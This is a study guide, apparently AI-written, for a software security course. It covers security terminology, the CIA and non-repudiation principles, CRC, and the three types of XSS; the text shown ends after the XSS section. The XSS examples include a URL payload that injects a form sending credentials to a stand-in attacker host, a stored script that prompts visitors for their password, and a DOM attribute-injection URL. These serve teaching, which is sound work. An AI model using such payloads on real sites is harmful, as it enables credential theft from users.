# 🛡️ Software Security & Client-Side Vulnerabilities — Complete Study Guide

**Sources (read in full):**
- 📘 **Deck 1 — "Software Security, Lecture 1"** (18 slides) → cited below as **[SS-n]**
- 📗 **Deck 2 — "CSE 4531 Client Side Vulnerabilities"** (15 slides) → cited below as **[WEB-n]**

> **Honest notes on what this guide does and doesn't contain**
> - **No past papers were uploaded**, so I could **not** honestly mark anything `[EXAM-CRITICAL]`. Instead I use **⭐ `[SLIDE-FLAGGED]`** for topics the slides themselves single out (they pose a question, set class work, or answer an FAQ). Those are the best bets for a scenario quiz. If you send past papers later, I can convert these into real `[EXAM-CRITICAL]` tags.
> - **The slides contain no formulas.** The only calculation-like procedure is the **CRC binary division** on [SS-14], so Part C is a full CRC problem bank (verified by running code, not by hand).
> - Anything I added that is **not on the slides** is marked **📎 Beyond the slides** so you never confuse it with lecture content.
> - Legend per topic: 🧸 *Imagine this* · 📖 *Bookish definition* · ✏️ *Easy definition* · 🌍 *Real-world example*

---

# 📑 INDEX & BIG PICTURE

## Index
| # | Section | Deck |
|---|---|---|
| 0 | Index + Big-picture diagram | — |
| A | **Software Security Foundations** (A1–A12) | SS |
| B | **Client-Side Vulnerabilities: XSS & CSRF** (B1–B9) | WEB |
| C | **CRC Math Problem Bank** (the only "formula-like" content) | SS-14 |
| D | **Gap-Closer: common confusions** (side-by-side tables) | both |
| E | **Q&A Practice Session** (38 questions: MCQ, short, scenario) | both |

## The big picture (one-page mental map)

```mermaid
flowchart TD
    ROOT["SOFTWARE SECURITY<br/>keep software working while under attack"]

    ROOT --> A["PART A: Foundations (Lecture 1)"]
    ROOT --> B["PART B: Client-side attacks (Web deck)"]

    A --> A1["WHY it matters<br/>breaches, unpatched bugs"]
    A --> A2["WHAT it is<br/>Software Sec vs App Sec<br/>Security vs Dependability"]
    A --> A3["VOCABULARY<br/>asset - attack path - attack surface<br/>threat - defect - vulnerability<br/>principal, secrecy, privacy, risk, hazard"]
    A --> A4["PAPERWORK<br/>Policy then Protection Profile then Security Target"]
    A --> A5["PEOPLE PROBLEM<br/>Security Dilemma, usability, patch timeline"]
    A --> A6["GOALS = Security Principles<br/>(Software Assurance)"]

    A6 --> C["Confidentiality<br/>encryption"]
    A6 --> I["Integrity<br/>CRC, hash"]
    A6 --> AV["Availability<br/>redundancy; DoS, DDoS, ransomware"]
    A6 --> NR["Non-repudiation<br/>logs, digital signature"]

    B --> X["XSS: attacker's JavaScript runs in victim's browser"]
    B --> CS["CSRF: attacker makes victim's browser send a forged request"]

    X --> X1["Reflected<br/>payload in the request URL"]
    X --> X2["Stored<br/>payload saved in database"]
    X --> X3["DOM-based<br/>bug in client-side JS"]
    X --> XP["Prevent: encode output,<br/>filter input, response headers"]

    CS --> CS1["3 conditions:<br/>relevant action, cookie session,<br/>no unpredictable params"]
    CS --> CS2["Build: capture request,<br/>craft hidden-form page, lure victim"]
    CS --> CSP["Defend: CSRF token,<br/>SameSite cookie, Referer check"]

    X -. "two-way vs one-way" .- CS
    XP -. "CSRF token can stop reflected XSS" .- CSP
    C -. "attacks on these principles" .- B
    I -. "attacks on these principles" .- B
```

**How to read it:** Part A is the *language and goals* of security (what we're protecting and why). Part B is two *concrete attacks* on those goals (XSS and CSRF mostly break **confidentiality** and **integrity** of a user's session).

**Same map as plain text (in case your viewer doesn't render Mermaid):**
```
SOFTWARE SECURITY
├── A. Foundations (Lecture 1)
│   ├── Why: breaches (Target, Sony, Bangladesh Bank, Equifax), unpatched bugs
│   ├── What: Software Sec (proactive) vs App Sec (reactive); Dependability = Reliability + Security
│   ├── Vocabulary: Asset → Attack path → Attack surface; Threat; Defect → Vulnerability
│   ├── Concepts: principal, secrecy, privacy, confidentiality, anonymity, integrity, authenticity
│   ├── Safety words: hazard, critical system, risk, uncertainty, safety
│   ├── Paperwork: Security Policy → Protection Profile → Security Target
│   ├── Dilemma: devs vs security vs usability; discovery→disclosure→patch curve
│   └── Software Assurance → Principles: Confidentiality | Integrity | Availability | Non-repudiation
└── B. Client-side (Web deck)
    ├── XSS: Reflected | Stored | DOM  → prevent: encode, filter, headers
    └── CSRF: 3 conditions → 3-step attack → defences: token, SameSite, Referer
         └── XSS (two-way) vs CSRF (one-way); CSRF token can block reflected XSS
```

---

# PART A — SOFTWARE SECURITY FOUNDATIONS (Lecture 1)

---

## A1. What is Software Security? `[SS-2]`

🧸 **Imagine this:** Two ways to protect a house. (1) Build a normal house and hire guards and alarms around it. (2) Build the house itself with walls that can't be knocked down and doors that can't be picked, so it keeps working even while burglars attack it. **Software security is option 2.** The guards-and-alarms are "security *software*".

📖 **Bookish:** Software security is the engineering of software so that it continues to function correctly under malicious attack; it is the ability of software to **recognize, resist, tolerate, and recover** from events that threaten it. Its goal is better, defect-free software that functions robustly in its operational production environment.

✏️ **Easy:** Writing programs that stay safe and keep working even when someone is attacking them.

🌍 **Example:** A login form that is *written* so that malicious text in the username box is never run as code (software security) — versus buying a firewall and hoping it blocks the bad text (security software).

**⚠️ Not the same as "security software"** `[SS-2]` — firewalls, intrusion detection, and encryption tools protect the *environment around* the software. Software security is about the software's own correctness.

### The four abilities (sub-concepts)
| Ability | 📖 Bookish | ✏️ Easy | 🌍 Example |
|---|---|---|---|
| **Recognize** | Detect that a threatening event is occurring | Notice you're being attacked | App logs show 500 failed logins in a minute |
| **Resist** | Prevent the attack from succeeding | Make the attack fail | Input validation rejects the script in a form |
| **Tolerate** | Continue operating (possibly degraded) despite the attack | Keep running even when hurt | Site serves cached pages while under a DDoS |
| **Recover** | Restore normal operation after an incident | Get back up afterwards | Restore database from backup after ransomware |

> 📎 *Beyond the slides:* the examples in this table are mine; the slide only lists the four verbs.

---

## A2. Why Software Security? `[SS-3]`, cost of breaches `[SS-4]`

🧸 **Imagine this:** Imagine every road, hospital, bank and phone in a country runs on one big invisible machine made of software. One small crack in a part of it can bring down things that have nothing to do with that part.

📖 **Bookish:** Developed nations' economies and defence depend largely on the reliable execution of software. Software is ubiquitous, and its vulnerabilities are equally ubiquitous, jeopardizing personal identities, intellectual property, consumer trust, business services/operations/continuity, and critical infrastructure and government. Most successful attacks result from **(1) exploiting known, unpatched vulnerabilities** and **(2) insecure software configurations**; many of these are introduced during design and development. Because systems are increasingly **assembled from purchased parts**, vulnerabilities can exist before the software is even built.

✏️ **Easy:** Software is everywhere, so software bugs are everywhere too. Most hackers don't need genius tricks — they use old, known bugs nobody fixed, or settings nobody secured.

🌍 **Example:** Equifax (2017): attackers got in through a flaw that was *already known* — a perfect case of "known, unpatched vulnerability".  *(The "known flaw" detail is 📎 beyond the slides; the slide lists only the cost and records.)*

### Cost of prominent breaches `[SS-4]`
| Breach | Year | What was lost | Cost / outcome (as on slide) |
|---|---|---|---|
| **Target** | 2013 | 40M credit & debit records, 70M customer records | ~ $200M |
| **Sony** | 2014 | Employee personal info; copies of unreleased & future films | ~ $100M |
| **Bangladesh Bank cyber heist** | 2016 | Attempted $1B transfer | Got away with **$101M** |
| **Equifax** | 2017 | 605M user records | $700M |

**Four "supply-chain / design" implications (sub-points on the slide)**
- *Known & unpatched* → patching discipline matters.
- *Insecure configuration* → defaults and settings matter.
- *Introduced in design & development* → security must start early (links to A3).
- *Purchased parts* → you inherit other people's vulnerabilities.

---

## A3. Software Security vs Application Security `[SS-5]`

🧸 **Imagine this:** Building a house with strong walls from day one (software security) vs. adding extra locks after a burglary (application security).

| | **Software Security** | **Application Security** |
|---|---|---|
| 📖 Bookish | Defend against vulnerabilities and attacks by **building software securely in the first place** | Defend against vulnerabilities and attacks **after development and deployment** |
| ✏️ Easy | Prevent bugs while writing the code | Protect and patch the app once it's live |
| Approach | **Proactive** | **Reactive** |
| 🌍 Example | Designing the comment box to treat all input as text from day one | Discovering a comment-box exploit in production, then patching/filtering it |

---

## A4. Security vs Dependability `[SS-6]`

🧸 **Imagine this:** *Reliability* = "my key always opens my door." *Security* = "no one else's key ever opens my door." You need both for a door to be trustworthy.

📖 **Bookish:** The safety and security communities use different languages. For this course, **dependability = reliability + security**. Reliability and security are often strongly correlated in practice.

✏️ **Easy:** Dependable software works for the right people *and* fails for the wrong people.

| Part | 📖 Bookish | ✏️ Easy | 🌍 Example (from slide) |
|---|---|---|---|
| **Reliability** | The system does what authorized users expect | Good guys can do their job | *"Bob will be able to read this file"* |
| **Security** | The system prevents unauthorized actions | Bad guys can't | *"The Chinese Government won't be able to read this file"* |

**Memory trick:** reliability statements say *who CAN*; security statements say *who CAN'T*.

---

## A5. Software Security Terminologies `[SS-7]`

🧸 **Imagine this — the castle story.** A castle holds treasure. The treasure is the **asset**. A bandit can reach it via the front gate, a window, or a secret tunnel — each route is an **attack path**; all routes together are the **attack surface**. A bandit *planning* a raid is the **threat**. A crack in the wall is a **defect**. A crack *that the bandit can actually reach and use* is a **vulnerability**.

![Slide 7 — Software Security Terminologies (red arrows = one attack path through the system to a protected asset)](images/SS_slide07.png)
*Caption: [SS-7] Terminology slide. The diagram shows nodes connected by many paths; the red path is one attack path ending at a protected asset (the key).*

| Term                        | 📖 Bookish (slide)                                                                            | ✏️ Easy                               | 🌍 Example (online shop)                                |
| --------------------------- | --------------------------------------------------------------------------------------------- | ------------------------------------- | ------------------------------------------------------- |
| **Asset**                   | Objects which require protection                                                              | The valuable thing                    | Customer database, payment data                         |
| **Attack path / vector**    | Mechanism/technique applied to access an asset                                                | One route to the asset                | Malicious link in a search box → script → cookie theft  |
| **Attack surface**          | Sum of all possible attack paths                                                              | All routes added up                   | Every form, URL parameter, API, login page, admin panel |
| **Threat**                  | Potential danger that might cause harm or damage to a system                                  | Something that *could* hurt           | A criminal group that targets shops                     |
| **Defect / weakness / bug** | Errors that might result in unexpected or undesired behaviour                                 | A mistake in the software             | Search page forgets to check input                      |
| **Vulnerability**           | a specific type of defect that an attacker can exploit to compromise the security of a system | A defect an attacker can actually use | That unchecked input can be turned into a script        |

**Relationship chain:** `Defect → (reachable & exploitable) → Vulnerability → exploited by Threat via Attack path → harms Asset`.

**Key logic:** *Every vulnerability is a defect, but not every defect is a vulnerability.* A typo in a button label is a defect, not a vulnerability. **Adding features usually increases the attack surface; removing unused features shrinks it** *(📎 beyond slides)*.

---

## A6. Principals and the "privacy family" `[SS-8]`

🧸 **Imagine this:** Think of a school. A *principal* in security isn't the head teacher — it's *anyone or anything that can act or be talked to*: you, your phone, "the guard on duty", or "Alice, or Bob when he's covering for Alice".

### A6.1 Principal (and its 4 subtypes)
📖 **Bookish:** A *principal* is an entity that can take part in a security interaction. ✏️ **Easy:** Any "who" in a security story.

| Subtype          | 📖 Bookish                                | ✏️ Easy                   | 🌍 Example                                     |
| ---------------- | ----------------------------------------- | ------------------------- | ---------------------------------------------- |
| **Person**       | A human individual                        | A human                   | Alice                                          |
| **Equipment**    | A device acting as a party                | A machine                 | PC, phone, smartcard, car                      |
| **Role**         | A function held by whoever is on duty     | A job-title, not a person | "The officer of the watch"                     |
| **Complex role** | A combination or delegation of principals | Role with conditions      | "Alice **or** Bob", "Bob deputising for Alice" |

### A6.2 The privacy family (these are classic mix-up questions!)
| Term | 📖 Bookish (slide) | ✏️ Easy | 🌍 Example |
|---|---|---|---|
| **Secrecy** | **Technical** — mechanisms limiting the number of principals who can access information | The *tools* that keep info hidden | Encrypting a file so only 2 people can open it |
| **Privacy** | Control of **your own** secrets | *You* decide who sees *your* info | You choose not to share your medical history |
| **Confidentiality** | An **obligation** to protect **someone else's** secrets | *You* must guard *their* info | Doctor must keep your records private (slide: *"medical privacy is protected by your doctors' obligation of confidentiality"*) |
| **Anonymity** | Ranges from not being able to **identify** subjects to not being able to **link their actions**; often about access to **metadata** | Nobody knows who you are / which actions are yours | Posting on a forum under no name; even IP/timing (metadata) shouldn't give you away |
| **Integrity** (of an object) | The object has **not been altered since the last authorised modification** | Nobody sneaked in changes | A grade sheet that only the examiner changed |
| **Authenticity** | You are speaking to **the right principal** | You're talking to who you think you are | Verifying the website really is your bank |

**One-line separator:** Secrecy = the *mechanism*. Privacy = *my* data, *my* control. Confidentiality = *your* data, *my* duty.

---

## A7. Safety-side vocabulary `[SS-9]`

🧸 **Imagine this:** A wet floor is a **hazard**. Someone slipping and breaking a leg is the **accident**. The *chance* of that happening is the **risk**. If you can't even estimate the chance, that's **uncertainty**. A floor where nobody ever slips = **safety**.

| Term | 📖 Bookish (slide) | ✏️ Easy | 🌍 Example |
|---|---|---|---|
| **Hazard** | A set of conditions on a system / its environment where failure can lead to an accident | A dangerous setup | Radiation machine with a software bug in dose control |
| **Critical system / process / component** | One whose **failure will lead to** an accident | If it breaks, harm follows | The dose-calculation module |
| **Risk** | The **probability** of an accident | How likely | "1 in 10,000 treatments" |
| **Uncertainty** | Where the risk is **not quantifiable** | Can't put a number on it | A brand-new attack type with unknown likelihood |
| **Safety** | Freedom from accidents | Nothing bad happens | A year with zero incidents |

**Distinction:** *Risk* is a **known probability**; *uncertainty* is "we can't even say".

---

## A8. The "paperwork ladder": Security Policy → Protection Profile → Security Target `[SS-9]`

🧸 **Imagine this:** *School policy:* "Our school must be safe." *Protection profile:* "Rules every school gate must follow." *Security target:* "Exact rules for **Gate #3, made by Company X**."

| Level | 📖 Bookish (slide) | Length | ✏️ Easy | 🌍 Example (slide) |
|---|---|---|---|---|
| **Security Policy** | Concise statement of protection goals | typically < 1 page | The big promise | "Security principle for an **enterprise**" |
| **Protection Profile** | Detailed statement of protection goals | dozens of pages | Rules for a whole *kind* of product | "Security policy for **a firewall device**" |
| **Security Target** | Detailed statement of protection goals applied to a **particular system** | hundreds of pages | Rules for one specific product | "Security policy for **XYZ** firewall device" |

**Memory trick:** *Policy = enterprise · Profile = device type · Target = this exact product.* Size grows: **1 page → dozens → hundreds**.

⭐ **`[SLIDE-FLAGGED]`** — the class-work slides [SS-17, SS-18] ask you to write all three for a service. See **A12**.

---

## A9. The Software Security Dilemma `[SS-10, SS-11]` ⭐ `[SLIDE-FLAGGED]`

🧸 **Imagine this:** A chef is paid to cook fast and tasty. Washing hands twice and checking the fridge temperature slows them down and isn't the thing customers see — so it gets skipped. Developers are the chef; security is the hand-washing.

📖 **Bookish:** Security is typically not the primary competence or focus of developers and designers; it is frequently viewed as an impediment to functionality; and security often contrasts with usability.

✏️ **Easy:** Developers are paid for features, not safety, and safe things are annoying to use — so security loses.

**Numbers on the slide (memorize):**
- **86%** of developers do **not** view application security as top priority
- **29%** believe vulnerability-free code needs to be prioritized
- **67%** shipped code with **known** vulnerabilities

![Slide 10 — Software Security Dilemma: the usability–security spectrum](images/SS_slide10.png)
*Caption: [SS-10] Spectrum from "Convenient, least secure" (red) to "Inconvenient, most secure" (green). "You want to be here" marks the password-manager zone.*

### The usability ↔ security spectrum (subtypes of user behaviour)
| Position | 📖 What it is | ✏️ Easy | 🌍 Example |
|---|---|---|---|
| Convenient, least secure | One trivial password for everything | Easiest, weakest | `abc123` everywhere |
| **Most users** | ~5 passwords reused everywhere | Typical, still weak | Same Gmail password on 20 sites |
| **Password manager (sweet spot)** | Unique passwords + one master passphrase | Strong **and** practical | `PurpleMonkeyDishwasherFlyingSaucer7` as master passphrase |
| **Military** | Perfectly random passwords stored in a safe | Very strong, awkward | Random strings kept in a vault |
| Inconvenient, most secure | Perfectly random passwords, memorised | Strongest, nearly impossible | Memorising 20 random 30-char strings |

### Bad Effects of the Dilemma — the intrusion curve `[SS-11]`

![Slide 11 — Bad Effects of the Dilemma: intrusions over time](images/SS_slide11.png)
*Caption: [SS-11] Number of intrusions vs time with three vertical markers: Discovery → Disclosure → Patch released.*

**Reading the graph (step by step):**
1. **Discovery** — a vulnerability is found (maybe only by a few). Intrusions are low but rising slowly.
2. **Disclosure** — the vulnerability becomes public. Intrusions **jump sharply** (many attackers now know).
3. **Patch released** — a fix exists, **but intrusions keep rising and peak shortly after** (a patch existing ≠ patch installed; users/companies delay).
4. Later, as systems get patched, intrusions **fall**.

**Why it matters:** the delay between *patch release* and *patch applied* is the danger window — this is the "known, unpatched vulnerability" from [SS-3].

> 📎 *Beyond the slides:* the slide shows the curve but does not explain the peak after the patch; reason (2)–(3) above is the standard interpretation.

---

## A10. Software Assurance & Security Principles `[SS-12]`

🧸 **Imagine this:** A bridge inspector's certificate saying "this bridge does what it's supposed to, has no hidden cracks (accidental or deliberately planted), and can stand storms." Software assurance is that certificate for software.

📖 **Bookish — Software Assurance:** The application of technologies and processes to achieve a required level of confidence that software systems and services **(1) function in the intended manner, (2) are free from accidental or intentional vulnerabilities, (3) provide security capabilities appropriate to the threat environment, and (4) recover from intrusions and failures.**

✏️ **Easy:** Proof-level confidence that the software works, is not secretly broken or booby-trapped, matches the danger level it faces, and can bounce back.

🌍 **Example:** Before launching a banking app, a team code-reviews it, scans it, tests its backup restore — then can claim a *level of confidence*.

📖 **Bookish — Security Principles:** Standards designed to minimize the vulnerability of systems and services to attackers who may obtain unauthorized access to sensitive data and misuse it.
✏️ **Easy:** The basic goals every secure system aims for.

**The major ones:** **Confidentiality · Integrity · Availability · Non-repudiation** (A11).

---

## A11. The four security principles in depth `[SS-13 → SS-16]`

### A11.1 Confidentiality `[SS-13]` ⭐ `[SLIDE-FLAGGED]`

🧸 **Imagine this:** A letter in a **locked box**. Anyone can see the box in the post office; only the person with the key can read the letter.

📖 **Bookish:** Resources can only be accessed by authorized entities, where *access* means an authorized person can **understand or use** the resource.

✏️ **Easy:** Only the right people can read/use the secret.

🌍 **Example:** A student's results visible only to the student and the registrar.

| Aspect | Detail |
|---|---|
| **Technique** | **Encryption**; restricting **physical storage media** to authorized personnel |
| **Loss of confidentiality** | **Sending sensitive information to unauthorized personnel** |
| ⭐ **Slide question** | *Someone intercepts an **encrypted** confidential message hoping to read it. Violation?* → **No.** Confidentiality means unauthorized entities **cannot understand** the data. *Knowing a secret exists is not a breach.* |

> 📎 *Beyond the slides:* if the attacker *could* decrypt it, then yes — that is the loss. Hiding the *fact* that communication happens falls under **anonymity/metadata** (A6), not confidentiality.

### A11.2 Integrity `[SS-14]`

🧸 **Imagine this:** A sealed exam paper with a **tamper-evident seal**. If someone opens and re-glues it, the broken seal shows it.

📖 **Bookish:** Information resources cannot be modified or altered by unauthorized entities.

✏️ **Easy:** Nobody can secretly change the data.

🌍 **Example (slide):** Changing a student's **CGPA** in the results database without authorization is a **loss of integrity**.

![Slide 14 — Integrity and CRC code generation](images/SS_slide14.png)
*Caption: [SS-14] Binary long division for CRC generation: dividend 100100 + 000 appended, divisor 1101, quotient 111101, remainder 001 (highlighted).*

**Techniques (subtypes):**
| Technique | 📖 Bookish | ✏️ Easy | 🌍 Example |
|---|---|---|---|
| **CRC code** | A check value obtained as the remainder of a modulo-2 (XOR) division of the data (with zeros appended) by a fixed divisor | A short "fingerprint" to spot changes | Network frames, file transfers: receiver recomputes and compares |
| **Hash function (MD5, SHA-256)** | A function mapping data of any size to a fixed-size digest; any change in the data changes the digest | A strong fingerprint | Publishing a download's SHA-256 so users can check it wasn't tampered with |

**CRC in plain steps** (full practice in **Part C**):
1. Append *(divisor bits − 1)* zeros to the data.
2. Divide using XOR (no borrowing) by the divisor.
3. The **remainder** is the CRC; send `data + remainder`.
4. Receiver divides the received bits by the same divisor: **remainder 0 → accept**, otherwise **reject**.

> 📎 *Beyond the slides:* CRC catches **accidental** errors; an attacker can simply recompute it, so it does **not** protect against deliberate tampering (see Part C, Problem 6). MD5 is also considered cryptographically broken today; the slide lists it as an example only.

### A11.3 Availability `[SS-15]`

🧸 **Imagine this:** A shop that must be open when customers arrive. Crowds blocking the door, or a thief locking the vault and demanding money, both stop the shop working.

📖 **Bookish:** Resources are accessible when needed to authorized entities.

✏️ **Easy:** The service works when you need it.

🌍 **Example:** A bank app that is up on salary day.

**Technique — Redundancy:** multiple servers saving the same data (if one fails, another answers).

![Slide 15 — Availability and the architecture of a DDoS attack](images/SS_slide15.png)
*Caption: [SS-15] DDoS architecture: Attacker → Handlers → many Zombies → all hit one Victim.*

**Losses of availability (subtypes):**
| Type | 📖 Bookish | ✏️ Easy | 🌍 Example |
|---|---|---|---|
| **DoS** (Denial of Service) | An attack that makes a resource unavailable by overwhelming or disabling it | One source floods you | One machine sending endless requests to a website |
| **DDoS** (Distributed DoS) | A DoS launched from **many compromised machines** coordinated by an attacker | Thousands of hijacked computers flood you | The diagram: attacker commands **handlers**, who command **zombies**, who all hit the **victim** |
| **Ransomware** | Malware that **encrypts system data**, making resources inaccessible until payment | Locks your files, demands money | Hospital records encrypted; hospital can't operate |

**Roles in the DDoS diagram:** *Attacker* (the boss) → *Handlers* (middle managers) → *Zombies* (hijacked computers) → *Victim*.

### A11.4 Non-Repudiation `[SS-16]` ⭐ `[SLIDE-FLAGGED]`

🧸 **Imagine this:** Signing a delivery receipt in ink. Later, you can't say "I never received it."

📖 **Bookish:** No party can deny the sending or receiving of a message if they sent or received it. It **supplements integrity**: if an authorized individual alters data maliciously, this can later be **proved**.

✏️ **Easy:** You can't deny what you did. ("Hacker can't say he's not a hacker.")

🌍 **Example:** An employee changes a grade and later says "not me" — **logs** show it was his account.

![Slide 16 — Non-repudiation and digital signature flow](images/SS_slide16.png)
*Caption: [SS-16] Alice signs "Hello Bob!" with her **private key**; Bob verifies with Alice's **public key**.*

**Techniques (subtypes):**
| Technique | 📖 Bookish | ✏️ Easy | 🌍 Example |
|---|---|---|---|
| **Logs** | Tamper-resistant records of who did what and when | A diary of actions | Audit log: "user ali12 edited CGPA at 10:42" |
| **Digital signature** | A value computed from a message using the sender's **private key**, verifiable by anyone using the sender's **public key** | An unforgeable signature | Alice signs with private key (red); Bob verifies with her public key (green) |

**⭐ The two slide questions on this page:**
1. *"Detect a problem in the bottom-right scenario."* — Two valid observations:
   - The diagram **only signs** the message — "Hello Bob!" travels in the clear. A signature gives **integrity + non-repudiation**, **not confidentiality** *(📎 my reading; the slide leaves it open)*.
   - The whole scheme depends on **Alice's private key staying secret** (next question).
2. *"What if someone steals Alice's private key?"* — The thief can sign **as Alice**; Bob will verify successfully; and Alice can later **claim "it wasn't me, my key was stolen"** — non-repudiation collapses. **That's why you should not write credentials/keys in text files.**

### A11.5 CIA+NR at a glance
| Principle       | Protects against              | Technique(s)                        | Loss example                                  |
| --------------- | ----------------------------- | ----------------------------------- | --------------------------------------------- |
| Confidentiality | Unauthorized **reading**      | Encryption, physical access control | Sending sensitive info to unauthorized person |
| Integrity       | Unauthorized **modification** | CRC, hash (MD5, SHA-256)            | Changing CGPA without authorization           |
| Availability    | **Denial** of access          | Redundancy                          | DoS/DDoS, ransomware                          |
| Non-repudiation | **Denying** actions           | Logs, digital signature             | Attacker claims "wasn't me"                   |

---

## A12. Class Work — writing Policy / Profile / Target `[SS-17, SS-18]` ⭐ `[SLIDE-FLAGGED]`

**Task:** Pick a service (Netflix, Brac Bank app…). Choose security principles; write security policies, protection profiles, security targets.

**The slide's sample answer (AB Bank mobile app):**
| Step | Content |
|---|---|
| Principles chosen | **Confidentiality** and **Integrity** |
| Security policies | *Confidentiality:* maintain servers that store unique user IDs/passwords. *Integrity:* a system that checks that the transfer amount is the amount the user sent. |
| Protection profile (Confidentiality) | All servers implement encryption; all user IDs and passwords are encrypted |
| Security target (Confidentiality) | Use **RSA** encryption |

**Notice the ladder:** goal (concise) → rules for the class of system (detailed) → specific technology (RSA). Each level gets *more specific*.

**My practice answer — Netflix** *(📎 illustrative, not from slides)*
| Level | Confidentiality | Availability |
|---|---|---|
| Policy | Only the account owner may access account and payment data | Streaming must remain accessible to subscribers |
| Protection profile | All servers handling account data encrypt it in transit and at rest | Streaming services run on multiple redundant servers |
| Security target | Account database for *this* service encrypted with AES-256; traffic over TLS 1.3 | Content replicated across at least 3 data centres with automatic failover |

**Self-check for your own answer:** (1) Is the policy a *goal*, not a technique? (2) Does each profile line apply to a whole *class* of components? (3) Does each target name an *exact* product/algorithm/setting?

---

# PART B — CLIENT-SIDE VULNERABILITIES: XSS & CSRF (Web deck)

🧸 **Big idea in one picture:** A website you trust is like a friend who passes you notes. **XSS** = the attacker sneaks a *nasty note* into the friend's pile so the friend hands it to you. **CSRF** = the attacker tricks *you* into signing a form at your friend's desk without realising what it says.

---

## B1. XSS — Cross-Site Scripting `[WEB-2]`

🧸 **Imagine this:** A community notice board where anyone can pin a note. An attacker pins a note that *looks* like an official instruction ("Enter your password here"). Everyone who reads the board follows it. The **board (website) delivered the trap**.

📖 **Bookish:** The attacker manipulates a vulnerable website so that it returns **malicious JavaScript** to users. When the malicious code executes inside a victim's browser, the attacker can **fully compromise their interaction with the application**.

✏️ **Easy:** Trick a website into handing its visitors a bad script, which then runs as if the website itself wrote it.

🌍 **Example:** A search box that prints back whatever you typed — an attacker types a script instead of a word.

**Three types (subtypes):**
1. **Reflected XSS** — malicious script comes from the **current HTTP request**.
2. **Stored XSS** — malicious script comes from the website's **database**.
3. **DOM-based XSS** — vulnerability exists in **client-side code** rather than server-side code.

**Root cause (all three):** the application treats **untrusted data as trusted code/markup**.

---

### B1.1 Reflected XSS `[WEB-3, WEB-4]`

🧸 **Imagine this:** You shout "Gift!" into a shop's speaker and the shop repeats "You asked for: Gift!" back. If an attacker prepares a *special message* and tricks you into pressing the button that shouts it, the speaker repeats the attacker's words **to you, in the shop's voice**.

📖 **Bookish:** Occurs when an application receives data in an HTTP request and includes that data within the **immediate response** in an unsafe way.

✏️ **Easy:** The site *echoes* what you send it, without cleaning it. The attacker hides the bad script in a link.

🌍 **Example (from slide):**
- Normal URL: `https://insecure-website.com/search?term=gift` → page shows `<p>You have searched for gift</p>`.
- Attacker's URL: `https://insecure-website.com/search?term=<script><form action="https://exploited-server.com" method="POST">...</form></script>`
- The returned page now contains the attacker's form asking for **email and password**; when the victim submits, the data goes to **exploited-server.com** (the attacker).

![Slide 4 — Visual representation of Reflected XSS](images/WEB_slide04.png)
*Caption: [WEB-4] Left: normal page "You have searched for Gifts". Right: the crafted `term` value makes the page render the attacker's "Email:" form.*

**Step trace:**
1. Attacker finds a page that echoes a URL parameter without checking it.
2. Attacker builds a URL whose parameter value contains script/markup.
3. Attacker gets the victim to **open that URL** (link in a message, post, etc.).
4. Server puts the parameter into the response page **unchecked**.
5. Victim's browser renders it **as part of the genuine site** and runs/shows the attacker's content.
6. Victim types credentials → sent to the attacker's server.

**Key properties:** payload lives **in the request/URL** (nothing is saved); the victim must **click a crafted link**; affects **only the people who click**.

> 📎 *Beyond the slides:* the slide's payload is a simplified illustration of "attacker-controlled markup gets rendered". Real payloads use whatever HTML/JS the browser will execute.

---

### B1.2 Stored XSS `[WEB-5]`

🧸 **Imagine this:** A graffiti wall in a public hallway. One person writes a fake "Please enter your password to read the rest" note on the wall. **Every** person who walks past is shown it — the attacker doesn't need to chase anyone.

📖 **Bookish:** Occurs when an application receives data from an **untrusted source** and includes that data within its **later HTTP responses** in an unsafe way.

✏️ **Easy:** The poison is **saved** on the website (usually its database) and served to everyone who views that page.

🌍 **Example (from slide):** A blog lets anyone comment ("This blog is very helpful"). The site stores comments **without checking whether it's plain text or JavaScript**. The attacker comments:
`<script> var vv = prompt("Enter your password to see the blog : ",""); /* code to send vv to attacker's server */ </script>`
Every visitor to that blog now sees a prompt asking for their password; innocent users who comply get their profile hijacked until recovered.

**Step trace:**
1. Attacker posts a comment containing a script.
2. Site stores it in the database **without checking**.
3. Any later visitor requests the blog page.
4. Server builds the page **including the stored comment**.
5. Visitor's browser executes the script → password prompt → data sent to attacker.

**Key properties:** payload is **persistent** (in the database); **no crafted link needed**; affects **everyone who views** the page → generally **wider impact** than reflected.

---

### B1.3 DOM-based XSS `[WEB-6]`

🧸 **Imagine this:** A restaurant gives you a **build-it-yourself** kit (the page's JavaScript). The kit tells you "write whatever the customer says on the sign." If the customer's words *contain instructions*, **you** (the browser) build a harmful sign yourself. The kitchen (server) never even saw the harmful words.

📖 **Bookish:** Occurs when an application contains client-side JavaScript that processes data from an **untrusted source** in an unsafe way, usually by **writing the data back to the DOM**.

✏️ **Easy:** The bug is in the **page's own JavaScript**, not in the server code. The browser itself builds the attack.

🌍 **Example (from slide):**
```js
function trackSearch(query) {
    document.write('<img src="/resources/images/tracker.gif?searchTerms=' + query + '">');
}
var query = (new URLSearchParams(window.location.search)).get('search');
if (query) { trackSearch(query); }
```
Attack URL: `...web-security-academy.net/?search=%22+onload%3D%22alert%28%29`
(URL-decoded: `?search=" onload="alert()`)

![Slide 6 — DOM XSS: vulnerable JavaScript and the resulting HTML](images/WEB_slide06.png)
*Caption: [WEB-6] Top: normal result `<img src=".../tracker.gif?searchTerms=atigonfire">`. Bottom: after the attack, the `<img>` tag gains an `onload="alert()"` attribute.*

**Step trace (the part students miss):**
1. JS reads `search` from the **URL** (`window.location.search`) → value is `" onload="alert()`.
2. `document.write` **concatenates** it into the string: `<img src="…tracker.gif?searchTerms=` + **`" onload="alert()`** + `">`.
3. Final HTML: `<img src="…searchTerms=" onload="alert()">`.
4. The first `"` **closes** the `src` attribute early; `onload="alert()"` becomes a **new attribute**.
5. When the image loads, `onload` fires and **runs the attacker's JavaScript** (`alert()` is just a proof; the slide notes real code could retrieve user data and send it out, then be delivered by the URL like reflected XSS).

> 📎 *Beyond the slides (useful vocabulary):* the URL is the **source** (where untrusted data enters), `document.write` is the **sink** (where it becomes dangerous). DOM XSS = untrusted source reaches a dangerous sink without sanitising.

---

### B1.4 Side-by-side: the three XSS types
| | **Reflected** | **Stored** | **DOM-based** |
|---|---|---|---|
| Where is the payload? | In the **current HTTP request** (URL) | In the **database** | Usually in the **URL**, handled by browser JS |
| Where is the bug? | Server-side code | Server-side code | **Client-side JavaScript** |
| Persistent? | No | **Yes** | No (typically) |
| Victim must click a crafted link? | **Yes** | **No** — just visit the page | Yes (usually) |
| Who is affected? | Those who open the link | **Everyone** who views the page | Those who open the link |
